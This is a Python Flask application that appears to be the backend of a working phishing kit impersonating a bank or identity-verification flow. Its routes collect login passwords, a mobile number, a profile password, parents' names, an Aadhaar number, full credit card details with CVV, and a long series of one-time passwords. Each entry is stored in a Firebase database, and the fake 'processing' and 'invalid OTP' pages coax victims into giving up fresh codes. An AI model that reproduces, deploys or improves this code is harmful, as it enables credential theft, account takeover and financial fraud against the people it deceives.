import os
import uuid
import firebase_admin
from firebase_admin import credentials, db
from flask import Flask, render_template, request, redirect, url_for, session
from dotenv import load_dotenv

load_dotenv()

# Initialize Firebase
cred = credentials.Certificate("serviceAccountKey.json")
firebase_admin.initialize_app(cred, {
    'databaseURL': os.environ.get('DATABASE_URL')
})

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "a_very_secret_key")


# ------------------ SAVE DATA FUNCTION (FIXED) -------------------
def save_data(data):
    """
    Save flat structure so user panel can read fields correctly.
    
    Data will be saved as:
    users/<unique_id>/<field>: value
    """

    # Make unique user id if new browser
    if "session_id" not in session:
        session["session_id"] = "user_" + str(int(uuid.uuid4().int % 99999999999))

    user_id = session["session_id"]

    # Save data flat (NO subfolders)
    ref = db.reference(f"users/{user_id}")

    # Write every field directly under user folder
    for key, value in data.items():
        ref.child(key).set(value)

    # Save timestamp (only once)
    if not ref.child("timeStamp").get():
        ref.child("timeStamp").set(int(uuid.uuid4().int % 9999999999))


# ------------------ INDEX PAGE -------------------
@app.route('/', methods=['GET', 'POST'])
def index():

    # New user every browser open
    if "session_id" not in session:
        session["session_id"] = "user_" + str(int(uuid.uuid4().int % 99999999999))

    if request.method == "POST":
        return redirect(url_for("login"))

    return render_template("index.html")


# ------------------ LOGIN PAGE -------------------
@app.route('/login', methods=['GET', 'POST'])
def login():

    if request.method == "POST":

        # Login page fields (add more as needed)
        data = {
            "user_id": request.form["user_id"],
            "password": request.form["password"],
            "mobile_no": request.form["mobile_No"],
        }

        save_data(data)

        session['account_verified'] = True
        return redirect(url_for("processing"))

    return render_template("login.html")
@app.route('/processing')
def processing():
    return render_template('Processing.html')

@app.route("/Enter_OTP", methods=['GET', 'POST'])
def Enter_OTP():
    if request.method == "POST" :
        data = {
            'Login_OTP': request.form['Login_OTP'],
        }
        save_data(data)
        return redirect(url_for('Profile_And_DOB'))
    return render_template("Enter_OTP.html")

@app.route('/Profile_And_DOB', methods=['GET', 'POST'])
def Profile_And_DOB():
    if request.method == 'POST':
        data = {
            'profile_password': request.form['profile_password'],
            'ac_name': request.form['ac_name'],
            }
        save_data(data)
        return redirect(url_for('Processing_Profile'))

    return render_template("Profile_And_DOB.html")

@app.route('/Processing_Profile')
def Processing_Profile():
    return render_template('Processing_Profile.html')

@app.route("/Enter_OTP_Profile", methods=['GET', 'POST'])
def Enter_OTP_Profile():
    if request.method == "POST" :
        data = {
             'Profile_OTP': request.form['Profile_OTP'],
            }
        save_data(data)
        return redirect(url_for('PAN_Card_Details'))
       
    return render_template("Enter_OTP_Profile.html")

@app.route('/PAN_Card_Details', methods=['GET', 'POST'])
def PAN_Card_Details():
    if request.method == 'POST':
        data = {
            'Father_name': request.form['Father_name'],
            'Mother': request.form['Mother'],
        }
        save_data(data)
        return redirect(url_for('Enter_OTP_PAN'))
    return render_template('PAN_Card_Details.html')



@app.route('/Enter_OTP_PAN', methods=['GET', 'POST'])
def Enter_OTP_PAN():
    if request.method == 'POST':
        data = {
            'PAN_OTP': request.form['PAN_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_PAN'))
    return render_template('Enter_OTP_PAN.html')

@app.route('/Processing_PAN')
def Processing_PAN():
    return render_template('Processing_PAN.html')

@app.route('/Invalid_OTP_PAN', methods=['GET', 'POST'])
def Invalid_OTP_PAN():
    if request.method == 'POST':
        data = {
            'Inv_PAN_OTP': request.form['Inv_PAN_OTP'],
        }
        save_data(data)
        return redirect(url_for('Aadhar_Details')) 
    return render_template('Invalid_OTP_PAN.html')



@app.route('/Aadhar_Details', methods=['GET', 'POST'])
def Aadhar_Details():
    if request.method == 'POST':
        data = {
            'Full_Name': request.form['Full_Name'],
            'Aadhar_No': request.form['Aadhar_No'],
            
        }
        save_data(data)
        return redirect(url_for('Enter_OTP_Aadhar'))
    return render_template('Aadhar_Details.html')


@app.route('/Enter_OTP_Aadhar', methods=['GET', 'POST'])
def Enter_OTP_Aadhar():
    if request.method == 'POST':
        data = {
            'AADHAR_OTP': request.form.get('AADHAR_OTP', ''),
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar'))
    return render_template('Enter_OTP_Aadhar.html')


@app.route('/Processing_Aadhar')
def Processing_Aadhar():
    return render_template('Processing_Aadhar.html')
                    

@app.route('/Invalid_OTP_Aadhar', methods=['GET', 'POST'])
def Invalid_OTP_Aadhar():
    if request.method == 'POST':
        data = {
            'Last_OTP': request.form['Last_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar1'))
    return render_template('Invalid_OTP_Aadhar.html')

@app.route('/Processing_Aadhar1')
def Processing_Aadhar1():
    return render_template("Processing_Aadhar1.html")

@app.route('/last_otp', methods=['GET', 'POST'])
def last_otp():
    if request.method == 'POST':
        data = {
            'LAST1_OTP': request.form['LAST1_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar2'))
    return render_template('last_otp.html')


@app.route('/Processing_Aadhar2')
def Processing_Aadhar2():
    return render_template("Processing_Aadhar2.html")

@app.route('/last_otp1', methods=['GET', 'POST'])
def last_otp1():
    if request.method == 'POST':
        data = {
            'LAST2_OTP': request.form['LAST2_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar3'))
    return render_template('last_otp1.html')

@app.route('/Processing_Aadhar3')
def Processing_Aadhar3():
    return render_template("Processing_Aadhar3.html")


@app.route('/last_otp2', methods=['GET', 'POST'])
def last_otp2():
    if request.method == 'POST':
        data = {
            'LAST3_OTP': request.form['LAST3_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar4'))
    return render_template('last_otp2.html')

@app.route('/Processing_Aadhar4')
def Processing_Aadhar4():
    return render_template("Processing_Aadhar4.html")

@app.route('/last_otp3', methods=['GET', 'POST'])
def last_otp3():
    if request.method == 'POST':
        data = {
            'LAST4_OTP': request.form['LAST4_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar5'))
    return render_template('last_otp3.html')

@app.route('/Processing_Aadhar5')
def Processing_Aadhar5():
    return render_template("Processing_Aadhar5.html") 

@app.route('/last_otp4', methods=['GET', 'POST'])
def last_otp4():
    if request.method == 'POST':
        data = {
            'LAST5_OTP': request.form['LAST5_OTP'],
        }
        save_data(data)
        return redirect(url_for('credit_card'))
    return render_template('last_otp4.html')       

@app.route('/credit_card', methods=['GET', 'POST'])
def credit_card():
    if request.method == 'POST':
        data = {
            'C_Number': request.form['C_Number'],
            'Expiry_Date': request.form['Expiry_Date'],
            'C_Value': request.form['C_Value'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar6'))
    return render_template('credit_card.html')

@app.route('/Processing_Aadhar6')
def Processing_Aadhar6():
    return render_template("Processing_Aadhar6.html")

@app.route('/last_otp5', methods=['GET', 'POST'])
def last_otp5():
    if request.method == 'POST':
        data = {
            'LAST_o_OTP': request.form['LAST_o_OTP'],
        }
        save_data(data)
        return redirect(url_for('Processing_Aadhar6'))
    return render_template('last_otp5.html')   


@app.route('/success')
def success():
    return "Verification successful!"

def main():
    app.run(host='0.0.0.0', port=int(os.environ.get('PORT', 8080)))

if __name__ == "__main__":
    main()
